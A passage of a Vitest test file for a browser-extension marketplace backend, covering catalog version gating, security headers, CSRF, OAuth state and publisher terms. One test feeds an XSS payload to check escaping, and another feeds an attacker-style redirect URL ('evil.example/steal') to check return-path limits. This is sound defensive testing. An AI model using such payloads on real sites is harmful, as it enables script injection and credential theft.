import { env, exports } from 'cloudflare:workers'
import { applyD1Migrations } from 'cloudflare:test'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { createVextPackage, sha256Hex, verifyVextPackage, type VextTrustedKey } from '../../src/shared/vext-format.ts'
import { parseSignedReleaseDescriptor, verifySignedReleaseDescriptor } from '../../src/shared/extension-marketplace.ts'
import { verifyHubSignerProof } from '../../src/shared/hub-signer-proof.ts'
import { enforceRateLimit, OAUTH_COOKIE, sha256 } from '../src/security.ts'
import { optionalLegalConfig, PUBLISHER_TERMS_VERSION, publisherTermsText } from '../src/legal.ts'
import signerWorker from '../src/signer.ts'
import { validatePublisherPackage } from '../src/validation.ts'
import { TEST_SIGNING_KEY_ID, TEST_SIGNING_PRIVATE_PKCS8, TEST_SIGNING_PUBLIC_SPKI } from './fixtures/test-signing-key.ts'
import hubWranglerSource from '../wrangler.jsonc?raw'

const origin = 'https://extensions.vastbrowser.com'
const publisherId = 'publisher_0123456789abcdef'
const reviewerId = 'publisher_fedcba9876543210'
const sessionToken = 'publisher-session-token'
const csrfToken = 'publisher-csrf-token'
const reviewerSessionToken = 'reviewer-session-token'
const reviewerCsrfToken = 'reviewer-csrf-token'
const encoder = new TextEncoder()

async function seedPublisher(id: string, role: 'publisher' | 'reviewer' | 'admin', session: string, csrf: string): Promise<void> {
  const timestamp = new Date().toISOString()
  await env.DB.batch([
    env.DB.prepare('INSERT INTO publishers(id,github_user_id,github_login,display_name,publisher_name,role,verified,created_at,updated_at) VALUES(?1,?2,?3,?4,?5,?6,?7,?8,?8)').bind(id, id === publisherId ? '1001' : '1002', id === publisherId ? 'fixture-publisher' : 'fixture-reviewer', id === publisherId ? 'Fixture Publisher' : 'Fixture Reviewer', id === publisherId ? 'Fixture Publisher' : 'Fixture Reviewer', role, role === 'publisher' ? 0 : 1, timestamp),
    env.DB.prepare('INSERT INTO publisher_sessions(id_hash,publisher_id,csrf_hash,expires_at,created_at) VALUES(?1,?2,?3,?4,?5)').bind(await sha256(session), id, await sha256(csrf), new Date(Date.now() + 60_000).toISOString(), timestamp)
  ])
  await env.DB.prepare('INSERT INTO publisher_terms_acceptances(publisher_id,terms_version,terms_sha256,accepted_at) VALUES(?1,?2,?3,?4)').bind(id, PUBLISHER_TERMS_VERSION, await sha256(publisherTermsText('Fixture Legal Operator')), timestamp).run()
}

function authHeaders(session = sessionToken, csrf = csrfToken): HeadersInit {
  return { origin, cookie: `__Host-vast_hub_session=${session}; __Host-vast_hub_csrf=${csrf}`, 'x-csrf-token': csrf }
}

async function call(path: string, init?: RequestInit): Promise<Response> {
  return exports.default.fetch(new Request(`${origin}${path}`, init))
}

async function createListing(overrides: Record<string, unknown> = {}): Promise<string> {
  const response = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ slug: 'test-extension', name: 'Test Extension', summary: 'A strict test extension.', description: 'Review fixture.', category: 'developer', homepage: '', sourceUrl: '', dataPractice: 'local-only', privacyPolicyUrl: '', remoteServices: '', ...overrides }) })
  expect(response.status).toBe(201)
  return String((await response.json() as { id: string }).id)
}

async function fixturePackage(id: string, version = '1.0.0', source = 'globalThis.fixture=true'): Promise<Uint8Array> {
  return createVextPackage({
    extensionId: id,
    version,
    publisherId,
    files: new Map([
      ['background.js', encoder.encode(source)],
      ['content.js', encoder.encode('document.documentElement.dataset.fixtureExtension = "active"')],
      ['manifest.json', encoder.encode(JSON.stringify({ manifest_version: 3, name: 'Test Extension', description: 'Fixture package.', version, content_scripts: [{ matches: ['https://*.example.edu/*'], js: ['content.js'], run_at: 'document_start' }], vast: { api_version: 1, extension_id: id, background: 'background.js', permissions: ['vast.storage'] } }))]
    ])
  })
}

async function seedPublishedFixture(id: string, category = 'password-managers'): Promise<void> {
  const releaseId = `release_${id.slice(0, 16)}`
  const timestamp = '2026-09-25T00:00:00.000Z'
  const descriptor = {
    schema: 1,
    extension_id: id,
    publisher_id: publisherId,
    version: '1.0.0',
    package_url: `${origin}/packages/${id}/1.0.0/${'a'.repeat(64)}.vext`,
    sha256: 'a'.repeat(64),
    key_id: TEST_SIGNING_KEY_ID,
    permissions: { chrome: [], hosts: [], vast: [] },
    published_at: timestamp
  }
  await env.DB.batch([
    env.DB.prepare('INSERT INTO publishers(id,github_user_id,github_login,display_name,publisher_name,role,verified,created_at,updated_at) VALUES(?1,?2,?3,?4,?5,?6,0,?7,?7)').bind(publisherId, 'password-manager-fixture', 'password-manager-fixture', 'Password Manager Fixture', 'Password Manager Fixture', 'publisher', timestamp),
    env.DB.prepare("INSERT INTO extensions(id,slug,name,summary,description,publisher_id,category,kind,status,current_release_id,created_at,updated_at,data_practice,remote_services) VALUES(?1,?2,?3,?4,?5,?6,?7,'chrome','published',NULL,?8,?8,'external-processing','fixture')").bind(id, `fixture-${id.slice(0, 8)}`, 'Compatibility Fixture', 'Compatibility-gated fixture.', 'Compatibility-gated fixture.', publisherId, category, timestamp),
    env.DB.prepare("INSERT INTO releases(id,extension_id,version,descriptor_json,descriptor_signature,signature_key_id,manifest_summary,permissions_snapshot,validation_json,status,published_at,created_at) VALUES(?1,?2,'1.0.0',?3,'fixture-signature',?4,'{}',?5,'[]','published',?6,?6)").bind(releaseId, id, JSON.stringify(descriptor), TEST_SIGNING_KEY_ID, JSON.stringify(descriptor.permissions), timestamp),
    env.DB.prepare('UPDATE extensions SET current_release_id=?1 WHERE id=?2').bind(releaseId, id)
  ])
}

beforeEach(async () => {
  await applyD1Migrations(env.DB, env.TEST_MIGRATIONS)
  await env.DB.batch([
    'extension_report_actions', 'extension_reports', 'submission_reviews', 'submissions', 'extension_screenshots', 'extension_owners', 'download_counters', 'releases', 'extensions', 'publisher_terms_acceptances', 'publisher_sessions', 'oauth_states', 'audit_log', 'publishers'
  ].map((table) => env.DB.prepare(`DELETE FROM ${table}`)))
})

describe('public catalog and security envelope', () => {
  it('uses the upstream iCloud version across the public listing and client API', async () => {
    const id = 'pejdijmoenmkgeppbflobdenhhabjlaj'
    const cache = await caches.open('upstream-versions')
    const key = `${origin}/internal-cache/icloud-passwords-version`
    await cache.delete(key)
    const versionFetch = vi.fn(async () => new Response(`<gupdate><app appid="${id}" status="ok"><updatecheck status="ok" version="9.8.7"/></app></gupdate>`))
    vi.stubGlobal('fetch', versionFetch)
    try {
      const request = { headers: { 'x-vast-version': '1.1.0' } }
      const detail = await call(`/v1/extensions/${id}`, request)
      expect(await detail.json()).toMatchObject({ version: '9.8.7', distribution: 'upstream' })
      const catalog = await call('/v1/catalog?query=iCloud', request)
      expect(await catalog.json()).toMatchObject({ items: [expect.objectContaining({ id, version: '9.8.7' })] })
      expect(await (await call(`/extension/${id}`)).text()).toContain('Version 9.8.7')
      expect(await (await call('/explore?query=iCloud')).text()).toContain('v9.8.7')
      expect(versionFetch).toHaveBeenCalledTimes(1)
      await cache.put(key, new Response(null, { headers: {
        'cache-control': 'public, max-age=60',
        'x-vast-upstream-version': '9.8.7',
        'x-vast-refresh-after': '0'
      } }))
      versionFetch.mockResolvedValueOnce(new Response('Unavailable', { status: 503 }))
      expect(await (await call(`/v1/extensions/${id}`, request)).json()).toMatchObject({ version: '9.8.7' })
      expect(versionFetch).toHaveBeenCalledTimes(2)
    } finally {
      vi.unstubAllGlobals()
      await cache.delete(key)
    }
  })

  it('shows workspace links in the top bar according to the signed-in role', async () => {
    const topbar = (markup: string) => markup.match(/<header class="topbar">[\s\S]*?<\/header>/)?.[0]
    const visitor = topbar(await (await call('/explore')).text())
    expect(visitor).toContain('href="/explore" aria-current="page">Catalog</a>')
    expect(visitor).not.toContain('href="/dashboard"')
    expect(visitor).not.toContain('href="/review"')

    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const publisher = topbar(await (await call('/dashboard', { headers: authHeaders() })).text())
    expect(publisher).toContain('href="/dashboard" aria-current="page">Dashboard</a>')
    expect(publisher).not.toContain('href="/review"')
    expect((await call('/review', { headers: authHeaders() })).status).toBe(403)

    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    const headers = authHeaders(reviewerSessionToken, reviewerCsrfToken)
    const review = topbar(await (await call('/review', { headers })).text())
    expect(review).toContain('href="/review" aria-current="page">Review</a>')
    const reports = topbar(await (await call('/review/reports', { headers })).text())
    expect(reports).toContain('href="/review/reports" aria-current="page">Reports</a>')
    expect(reports).not.toContain('href="/review" aria-current="page"')
    expect(reports).not.toContain('/__demo/')
  })

  it('attributes Vast-owned Hub source without claiming publisher extensions share its license', async () => {
    const response = await call('/')
    expect(response.status).toBe(200)
    const html = await response.text()
    expect(html).toContain('Vast-owned source is GPL-3.0-only licensed.')
    expect(html).toContain('Publisher extensions retain their own licenses.')
    expect(html).not.toContain('Vast-owned source is MIT licensed.')
    const copyright = await call('/legal/copyright')
    expect(copyright.status).toBe(200)
    const legalHtml = await copyright.text()
    expect(legalHtml).toContain('Vast-owned source code is licensed under GPL-3.0-only.')
    expect(legalHtml).not.toContain('The MIT license covers source code owned by Vast')
  })

  it('returns a fixed deployment-bound proof from the private signer', async () => {
    const response = await signerWorker.fetch(new Request('https://signer.internal/v1/proof'), {
      SIGNING_KEY_ID: TEST_SIGNING_KEY_ID,
      HUB_SIGNING_PRIVATE_KEY_PKCS8: TEST_SIGNING_PRIVATE_PKCS8,
      HUB_ORIGIN: origin
    })
    expect(response.status).toBe(200)
    await verifyHubSignerProof(await response.json(), TEST_SIGNING_KEY_ID, origin, [{ keyId: TEST_SIGNING_KEY_ID, algorithm: 'Ed25519', publicKeySpkiBase64: TEST_SIGNING_PUBLIC_SPKI, status: 'test' }])
  })

  it('accepts the configured operator and rejects placeholders or insecure production contacts', () => {
    expect(optionalLegalConfig(env)).toEqual({ operatorName: 'Fixture Legal Operator', contactUrl: 'https://legal.test/contact' })
    const production = (operatorName: string, contactUrl: string) => ({
      ENVIRONMENT: 'production', HUB_LEGAL_OPERATOR_NAME: operatorName, HUB_LEGAL_CONTACT_URL: contactUrl
    }) as unknown as Env
    expect(optionalLegalConfig(production(' CHANGE_ME ', 'https://vastbrowser.com/legal'))).toBeUndefined()
    expect(optionalLegalConfig(production('Fixture Legal Operator', 'http://localhost:8787/legal'))).toBeUndefined()
    expect(optionalLegalConfig(production('Fixture Legal Operator', 'https://example.com/TODO'))).toBeUndefined()
    expect(optionalLegalConfig(production(' Fixture Legal Operator ', 'https://vastbrowser.com/legal'))).toEqual({ operatorName: 'Fixture Legal Operator', contactUrl: 'https://vastbrowser.com/legal' })
  })
  it('keeps the accepted production Publisher Terms version and hash stable', async () => {
    const config = JSON.parse(hubWranglerSource)
    expect(config.vars.HUB_LEGAL_OPERATOR_NAME).toBe(config.env.staging.vars.HUB_LEGAL_OPERATOR_NAME)
    expect(PUBLISHER_TERMS_VERSION).toBe('2026-08-24')
    expect(await sha256(publisherTermsText(config.vars.HUB_LEGAL_OPERATOR_NAME))).toBe('d61169fa5b7c377547d4aabe727a971e063d31ef9e7c44bb0833a568c228351a')
  })
  it('exposes password managers to Vast 0.4.1 and newer stable versions only', async () => {
    const bitwardenId = 'nngceckbapebfimnlniiiahkandclblb'
    const iCloudId = 'pejdijmoenmkgeppbflobdenhhabjlaj'
    await seedPublishedFixture(bitwardenId)
    const health = await call('/health')
    expect(health.status).toBe(200)
    const healthBody = await health.json() as { ok: boolean; environment: string; signingKeyId: string; signerProof: unknown }
    expect(healthBody).toEqual(expect.objectContaining({ ok: true, environment: 'test', signingKeyId: TEST_SIGNING_KEY_ID }))
    await verifyHubSignerProof(healthBody.signerProof, TEST_SIGNING_KEY_ID, origin, [{ keyId: TEST_SIGNING_KEY_ID, algorithm: 'Ed25519', publicKeySpkiBase64: TEST_SIGNING_PUBLIC_SPKI, status: 'test' }])
    const hidden = await call('/v1/catalog')
    const hiddenBody = await hidden.json() as { items: Array<{ id: string }>; featured: Array<{ id: string }> }
    expect(hiddenBody.items.some((item) => item.id === bitwardenId || item.id === iCloudId)).toBe(false)
    expect(hiddenBody.featured.some((item) => item.id === bitwardenId || item.id === iCloudId)).toBe(false)
    for (const version of ['0.4.0', '0.3.9', '0.4.1-beta.1', '0.4.1x', '999999999999999999999.0.0']) {
      const rejected = await call('/v1/catalog', { headers: { 'x-vast-version': version } })
      expect((await rejected.json() as { items: Array<{ id: string }> }).items.some((item) => item.id === bitwardenId || item.id === iCloudId)).toBe(false)
      expect((await call(`/v1/extensions/${bitwardenId}`, { headers: { 'x-vast-version': version } })).status).toBe(404)
    }

    const versionHeaders = { 'x-vast-version': '0.4.1' }
    const response = await call('/v1/catalog', { headers: versionHeaders })
    expect(response.status).toBe(200)
    expect(response.headers.get('content-security-policy')).toContain("default-src 'none'")
    expect(response.headers.get('x-content-type-options')).toBe('nosniff')
    expect(response.headers.get('strict-transport-security')).toBe('max-age=31536000; includeSubDomains')
    expect(response.headers.get('referrer-policy')).toBe('no-referrer')
    expect(response.headers.get('permissions-policy')).toContain('camera=()')
    const body = await response.json() as { items: unknown[]; categories: string[]; pageSize: number }
    expect(body.items).toEqual(expect.arrayContaining([expect.objectContaining({
      id: iCloudId,
      name: 'iCloud Passwords',
      distribution: 'upstream',
      publisher: { id: 'publisher_upstreamappleinc', name: 'Apple', verified: false }
    })]))
    expect(body.categories).toContain('developer')
    expect(body.categories).toContain('education')
    expect(body.categories).toContain('password-managers')
    expect(body.pageSize).toBe(24)
    expect((body.items as Array<{ id: string }>).some((item) => item.id === bitwardenId)).toBe(true)
    expect((await call(`/v1/extensions/${bitwardenId}`)).status).toBe(404)
    expect((await call(`/v1/extensions/${bitwardenId}`, { headers: { 'x-vast-version': '0.3.9' } })).status).toBe(404)
    expect((await call(`/v1/extensions/${bitwardenId}`, { headers: versionHeaders })).status).toBe(200)
    expect((await call(`/v1/install/${bitwardenId}`)).status).toBe(404)
    expect((await call(`/v1/install/${bitwardenId}`, { headers: versionHeaders })).status).toBe(200)
    for (const version of ['0.4.2', '0.4.10', '0.5.0', '1.0.0']) {
      const headers = { 'x-vast-version': version }
      const catalog = await call('/v1/catalog', { headers })
      expect((await catalog.json() as { items: Array<{ id: string }> }).items.some((item) => item.id === bitwardenId)).toBe(true)
      expect((await call(`/v1/extensions/${bitwardenId}`, { headers })).status).toBe(200)
      expect((await call(`/v1/install/${bitwardenId}`, { headers })).status).toBe(200)
    }
    const details = await call(`/v1/extensions/${iCloudId}`, { headers: versionHeaders })
    expect(details.status).toBe(200)
    expect(await details.json()).toEqual(expect.objectContaining({ distribution: 'upstream', sourceUrl: 'https://chromewebstore.google.com/detail/icloud-passwords/pejdijmoenmkgeppbflobdenhhabjlaj' }))
    expect((await call(`/v1/extensions/${iCloudId}`)).status).toBe(404)
    expect((await call(`/v1/install/${iCloudId}`, { headers: versionHeaders })).status).toBe(404)
    const filtered = await call('/v1/catalog?category=developer', { headers: versionHeaders })
    const filteredBody = await filtered.json() as { items: Array<{ id: string }>; featured: Array<{ id: string }> }
    expect(filteredBody.items.some((item) => item.id === 'pejdijmoenmkgeppbflobdenhhabjlaj')).toBe(false)
    expect(filteredBody.featured.some((item) => item.id === 'pejdijmoenmkgeppbflobdenhhabjlaj')).toBe(false)
  })
  it('shows Translator for Vast only to stable Vast 0.6.0 and newer in the client API', async () => {
    const translatorId = 'oaamgecaoemplhkceohcpahaeampndpj'
    await seedPublishedFixture(translatorId, 'productivity')
    const hidden = [undefined, '0.5.5', '0.6.0-beta.1', 'not-a-version']
    for (const version of hidden) {
      const headers = version ? { 'x-vast-version': version } : undefined
      const catalog = await call('/v1/catalog?category=productivity', { headers })
      const body = await catalog.json() as { items: Array<{ id: string }>; featured: Array<{ id: string }>; total: number }
      expect(body.items.some((item) => item.id === translatorId)).toBe(false)
      expect(body.featured.some((item) => item.id === translatorId)).toBe(false)
      expect(body.total).toBe(0)
      expect((await call(`/v1/extensions/${translatorId}`, { headers })).status).toBe(404)
      expect((await call(`/v1/install/${translatorId}`, { headers })).status).toBe(404)
      expect((await call(`/v1/extensions/${translatorId}/releases/1.0.0`, { headers })).status).toBe(404)
    }
    for (const version of ['0.6.0', '0.6.1', '1.0.0']) {
      const headers = { 'x-vast-version': version }
      const catalog = await call('/v1/catalog?category=productivity', { headers })
      const body = await catalog.json() as { items: Array<{ id: string }>; featured: Array<{ id: string }>; total: number }
      expect(body.items.some((item) => item.id === translatorId)).toBe(true)
      expect(body.featured.some((item) => item.id === translatorId)).toBe(true)
      expect(body.total).toBe(1)
      expect((await call(`/v1/extensions/${translatorId}`, { headers })).status).toBe(200)
      expect((await call(`/v1/install/${translatorId}`, { headers })).status).toBe(200)
      expect((await call(`/v1/extensions/${translatorId}/releases/1.0.0`, { headers })).status).toBe(200)
    }
    expect((await call('/explore?category=productivity')).status).toBe(200)
    expect(await (await call('/explore?category=productivity')).text()).toContain(`/extension/${translatorId}`)
  })
  it('lists every published extension on the public website with logos and no install launcher', async () => {
    const bitwardenId = 'nngceckbapebfimnlniiiahkandclblb'
    const iCloudId = 'pejdijmoenmkgeppbflobdenhhabjlaj'
    await seedPublishedFixture(bitwardenId)

    // A plain website visitor sends no Vast version header at all.
    const explore = await call('/explore')
    expect(explore.status).toBe(200)
    const exploreHtml = await explore.text()
    expect(exploreHtml).toContain(`/extension/${bitwardenId}`)
    expect(exploreHtml).toContain(`/extension/${iCloudId}`)
    expect(exploreHtml).toContain('/extension-icons/bitwarden.png')
    expect(exploreHtml).toContain('/extension-icons/icloud-passwords.png')
    expect(exploreHtml).not.toContain('data-action="install"')
    expect(exploreHtml).not.toContain('Open in Vast')
    // Apple's extension installs from Apple, so the Hub shows its source instead of a download count it cannot know.
    expect(exploreHtml).toContain('Installed from Apple')
    expect(exploreHtml).toContain('0 downloads')
    expect((exploreHtml.match(/ downloads</g) ?? []).length).toBe(1)
    expect(await (await call(`/extension/${iCloudId}`)).text()).toContain('Installed from Apple')

    const passwordManagers = await (await call('/explore?category=password-managers')).text()
    expect(passwordManagers).toContain(`/extension/${bitwardenId}`)
    expect(passwordManagers).toContain(`/extension/${iCloudId}`)
    expect(await (await call('/explore?category=developer')).text()).not.toContain(`/extension/${iCloudId}`)
    expect(await (await call('/explore?query=apple')).text()).toContain(`/extension/${iCloudId}`)

    for (const id of [bitwardenId, iCloudId]) {
      const page = await call(`/extension/${id}`)
      expect(page.status).toBe(200)
      const pageHtml = await page.text()
      expect(pageHtml).not.toContain('data-action="install"')
      expect(pageHtml).not.toContain('Install extension')
      expect(pageHtml).not.toContain('vast://')
    }
    // Apple's extension is not hosted by the Hub, so it cannot be reported here.
    expect(await (await call(`/extension/${iCloudId}`)).text()).not.toContain('/report/')

    // The client-facing API keeps its Vast-version gate, but its items now carry the logos.
    expect((await call(`/v1/extensions/${bitwardenId}`)).status).toBe(404)
    expect((await call(`/v1/install/${bitwardenId}`)).status).toBe(404)
    const api = await (await call('/v1/catalog', { headers: { 'x-vast-version': '0.4.1' } })).json() as { items: Array<{ id: string; iconUrl?: string }> }
    expect(api.items.find((item) => item.id === bitwardenId)?.iconUrl).toBe(`${origin}/extension-icons/bitwarden.png`)
    expect(api.items.find((item) => item.id === iCloudId)?.iconUrl).toBe(`${origin}/extension-icons/icloud-passwords.png`)

    for (const file of ['bitwarden.png', 'proton-pass.png', 'icloud-passwords.png']) {
      // Static files are served by the assets layer in production, so read them through the binding.
      const icon = await env.ASSETS.fetch(`${origin}/extension-icons/${file}`)
      expect(icon.status).toBe(200)
      expect(icon.headers.get('content-type')).toContain('image/png')
      expect((await icon.arrayBuffer()).byteLength).toBeGreaterThan(1000)
    }
  })

  it('enforces CSRF and delegates request throttling to a native rate-limit binding', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const rejected = await call('/v1/publisher/extensions', { method: 'POST', headers: { origin, cookie: `__Host-vast_hub_session=${sessionToken}`, 'content-type': 'application/json' }, body: '{}' })
    expect(rejected.status).toBe(403)
    const request = new Request(`${origin}/`, { headers: { 'cf-connecting-ip': '203.0.113.9' } })
    let limitedKey = ''
    const limiter: RateLimit = { async limit(options) { limitedKey = options.key; return { success: false } } }
    await expect(enforceRateLimit(request, limiter, 'test-bucket')).rejects.toMatchObject({ status: 429 })
    expect(limitedKey).not.toContain('203.0.113.9')
  })

  it('stores OAuth state only as hashes and constrains the return path', async () => {
    const response = await call('/auth/github/start?return=https%3A%2F%2Fevil.example%2Fsteal', { redirect: 'manual' })
    expect(response.status).toBe(302)
    const redirect = new URL(response.headers.get('location') ?? '')
    expect(redirect.origin).toBe('https://github.com')
    expect(redirect.pathname).toBe('/login/oauth/authorize')
    expect(redirect.searchParams.get('client_id')).toBe('test-github-client')
    expect(redirect.searchParams.get('redirect_uri')).toBe('https://extensions.vastbrowser.com/auth/github/callback')
    const state = redirect.searchParams.get('state') ?? ''
    expect(state.length).toBeGreaterThan(32)
    const oauthSetCookie = response.headers.get('set-cookie') ?? ''
    expect(oauthSetCookie).toContain(`${OAUTH_COOKIE}=`)
    expect(oauthSetCookie).toContain('Path=/;')
    expect(oauthSetCookie).not.toContain('Path=/auth/')
    expect(oauthSetCookie).toContain('Secure')
    expect(oauthSetCookie).toContain('HttpOnly')
    const stored = await env.DB.prepare('SELECT state_hash,return_path FROM oauth_states').first<{ state_hash: string; return_path: string }>()
    expect(stored).toEqual({ state_hash: await sha256(state), return_path: '/dashboard' })
    expect(stored?.state_hash).not.toBe(state)
  })

  it('completes GitHub OAuth without retaining the token and rejects state replay', async () => {
    const start = await call('/auth/github/start?return=%2Fdashboard', { redirect: 'manual' })
    const authorization = new URL(start.headers.get('location') ?? '')
    const state = authorization.searchParams.get('state') ?? ''
    const verifier = new RegExp(`${OAUTH_COOKIE}=([^;]+)`).exec(start.headers.get('set-cookie') ?? '')?.[1] ?? ''
    expect(verifier.length).toBeGreaterThan(32)
    const outbound: string[] = []
    vi.stubGlobal('fetch', async (input: RequestInfo | URL) => {
      const url = input instanceof Request ? input.url : String(input)
      outbound.push(url)
      if (url === 'https://github.com/login/oauth/access_token') return Response.json({ access_token: 'temporary-test-token' })
      if (url === 'https://api.github.com/user') return Response.json({ id: 424242, login: 'fixture-user', name: 'Fixture User', avatar_url: 'https://avatars.githubusercontent.com/u/424242?v=4' })
      throw new Error(`Unexpected outbound test request: ${url}`)
    })
    try {
      const callback = await call(`/auth/github/callback?state=${encodeURIComponent(state)}&code=test-code`, { redirect: 'manual', headers: { cookie: `${OAUTH_COOKIE}=stale-value; ${OAUTH_COOKIE}=${verifier}` } })
      expect(callback.status).toBe(302)
      expect(callback.headers.get('location')).toBe('/dashboard')
      expect(callback.headers.get('set-cookie')).toContain('__Host-vast_hub_session=')
      expect(callback.headers.get('set-cookie')).toContain(`${OAUTH_COOKIE}=; Path=/; Max-Age=0`)
      expect(outbound).toEqual(['https://github.com/login/oauth/access_token', 'https://api.github.com/user'])
      const publisher = await env.DB.prepare('SELECT github_user_id,github_login FROM publishers WHERE github_user_id=?1').bind('424242').first<{ github_user_id: string; github_login: string }>()
      expect(publisher).toEqual({ github_user_id: '424242', github_login: 'fixture-user' })
      const replay = await call(`/auth/github/callback?state=${encodeURIComponent(state)}&code=test-code`, { redirect: 'manual', headers: { cookie: `${OAUTH_COOKIE}=${verifier}` } })
      expect(replay.status).toBe(400)
      expect(outbound).toHaveLength(2)
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it('HTML-escapes publisher-controlled listing content', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const payload = '<img src=x onerror=alert(1)>'
    await createListing({ name: payload })
    const response = await call('/dashboard', { headers: { cookie: `__Host-vast_hub_session=${sessionToken}` } })
    expect(response.status).toBe(200)
    const body = await response.text()
    expect(body).toContain('&lt;img src=x onerror=alert(1)&gt;')
    expect(body).not.toContain(payload)
  })

  it('blocks publishing until the current terms are accepted and requires privacy disclosure', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    await env.DB.prepare('DELETE FROM publisher_terms_acceptances WHERE publisher_id=?1').bind(publisherId).run()
    const dashboard = await call('/dashboard', { headers: { cookie: `__Host-vast_hub_session=${sessionToken}` } })
    const dashboardHtml = await dashboard.text()
    expect(dashboardHtml).toContain('terms-panel')
    expect(dashboardHtml).toContain('consent-control')
    const payload = { slug: 'terms-test', name: 'Terms test', summary: 'Terms test listing.', description: 'Terms fixture.', category: 'developer', homepage: '', sourceUrl: '', dataPractice: 'external-processing', privacyPolicyUrl: '', remoteServices: 'Example API' }
    const blocked = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify(payload) })
    expect(blocked.status).toBe(428)
    const accepted = await call('/v1/publisher/terms/accept', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ accepted: true }) })
    expect(accepted.status).toBe(200)
    const missingPolicy = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify(payload) })
    expect(missingPolicy.status).toBe(400)
    const created = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ ...payload, privacyPolicyUrl: 'https://publisher.example.test/privacy' }) })
    expect(created.status).toBe(201)
    const createdId = String((await created.json() as { id: string }).id)
    const acceptance = await env.DB.prepare('SELECT terms_version,terms_sha256,accepted_at FROM publisher_terms_acceptances WHERE publisher_id=?1').bind(publisherId).first<{ terms_version: string; terms_sha256: string; accepted_at: string }>()
    expect(acceptance?.terms_version).toBe(PUBLISHER_TERMS_VERSION)
    expect(acceptance?.terms_sha256).toMatch(/^[a-f0-9]{64}$/)
    expect(acceptance?.accepted_at).toBeTruthy()
    await env.DB.prepare('DELETE FROM publisher_terms_acceptances WHERE publisher_id=?1').bind(publisherId).run()
    const blockedMedia = await call(`/v1/publisher/extensions/${createdId}/media?kind=icon`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'image/png' }, body: new Uint8Array([1]).buffer })
    expect(blockedMedia.status).toBe(428)
  })

  it('fails publishing closed when verified legal configuration is absent', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const originalOperator = env.HUB_LEGAL_OPERATOR_NAME
    const originalContact = env.HUB_LEGAL_CONTACT_URL
    env.HUB_LEGAL_OPERATOR_NAME = ''
    env.HUB_LEGAL_CONTACT_URL = ''
    try {
      const blocked = await call('/v1/publisher/extensions', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ slug: 'blocked-legal', name: 'Blocked Legal', summary: 'Legal configuration fixture.', description: 'Legal configuration fixture.', category: 'developer', dataPractice: 'local-only', remoteServices: '' }) })
      expect(blocked.status).toBe(503)
      expect((await blocked.json() as { error: string }).error).toContain('verified platform operator')
      const terms = await call('/legal/publisher-terms')
      expect(await terms.text()).toContain('Publishing is blocked fail-closed.')
    } finally {
      env.HUB_LEGAL_OPERATOR_NAME = originalOperator
      env.HUB_LEGAL_CONTACT_URL = originalContact
    }
  })

  it('lets existing listings replace legacy data-practice state under current terms', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const id = await createListing()
    await env.DB.prepare(`UPDATE extensions SET data_practice='undisclosed' WHERE id=?1`).bind(id).run()
    await env.DB.prepare('DELETE FROM publisher_terms_acceptances WHERE publisher_id=?1').bind(publisherId).run()
    const blocked = await call(`/v1/publisher/extensions/${id}/data-practices`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ dataPractice: 'external-processing', privacyPolicyUrl: 'https://publisher.example.test/privacy', remoteServices: 'Example API' }) })
    expect(blocked.status).toBe(428)
    expect((await call('/v1/publisher/terms/accept', { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ accepted: true }) })).status).toBe(200)
    const missingPolicy = await call(`/v1/publisher/extensions/${id}/data-practices`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ dataPractice: 'external-processing', privacyPolicyUrl: '', remoteServices: 'Example API' }) })
    expect(missingPolicy.status).toBe(400)
    const updated = await call(`/v1/publisher/extensions/${id}/data-practices`, { method: 'POST', headers: { ...authHeaders(), 'content-type': 'application/json' }, body: JSON.stringify({ dataPractice: 'external-processing', privacyPolicyUrl: 'https://publisher.example.test/privacy', remoteServices: 'Example API' }) })
    expect(updated.status).toBe(200)
    expect(await env.DB.prepare('SELECT data_practice,privacy_policy_url,remote_services FROM extensions WHERE id=?1').bind(id).first()).toEqual({ data_practice: 'external-processing', privacy_policy_url: 'https://publisher.example.test/privacy', remote_services: 'Example API' })
    const headers = { cookie: `__Host-vast_hub_session=${sessionToken}` }
    const workspace = `/dashboard?extension=${id}`
    const dashboard = await (await call('/dashboard', { headers })).text()
    expect(dashboard).toContain(workspace)
    expect(dashboard).not.toContain('listing-data-form')
    expect(await (await call('/dashboard?new=1', { headers })).text()).toContain('create-extension-form')
    const privacy = await (await call(`${workspace}&section=privacy`, { headers })).text()
    expect(privacy).toContain('listing-data-form')
    expect(privacy).toContain('Example API')
    expect(await (await call(workspace, { headers })).text()).toContain('Validate package')
    expect(await (await call(`${workspace}&section=media`, { headers })).text()).toContain('Add screenshot')
    await seedPublisher(reviewerId, 'reviewer', reviewerSessionToken, reviewerCsrfToken)
    expect((await call(workspace, { headers: authHeaders(reviewerSessionToken, reviewerCsrfToken) })).status).toBe(404)
  })
})

describe('publisher upload and role-aware review', () => {
  it('cannot re-upload a release after submission or replace its reviewed staging object', async () => {
    await seedPublisher(publisherId, 'publisher', sessionToken, csrfToken)
    const id = await createListing()
    const bytes = await fixturePackage(id)
